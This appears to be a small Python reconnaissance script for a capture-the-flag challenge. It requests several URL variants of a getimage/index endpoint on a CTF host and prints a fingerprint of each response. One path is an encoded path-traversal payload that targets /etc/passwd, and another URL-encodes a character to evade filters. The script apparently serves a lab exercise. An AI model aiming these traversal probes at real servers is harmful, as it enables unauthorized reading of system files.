#!/usr/bin/env python3
import hashlib
import re

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327"
URLS = [
    "/getimage",
    "/getimage/",
    "/getimage.php/",
    "/getimage.php/1",
    "/getimage.php/.%2e/.%2e/etc/passwd",
    "/index",
    "/index/",
    "/index.php/",
    "/%67etimage.php?id=1&quality=75",
]

for u in URLS:
    r = requests.get(ROOT + u, timeout=8, allow_redirects=False)
    body = re.sub(rb"[^ -~\n\r\t]", b".", r.content[:220]).decode("latin1", "replace").replace("\n", "\\n")
    print(u, r.status_code, r.headers.get("content-type"), len(r.content), hashlib.sha256(r.content).hexdigest()[:12], body)
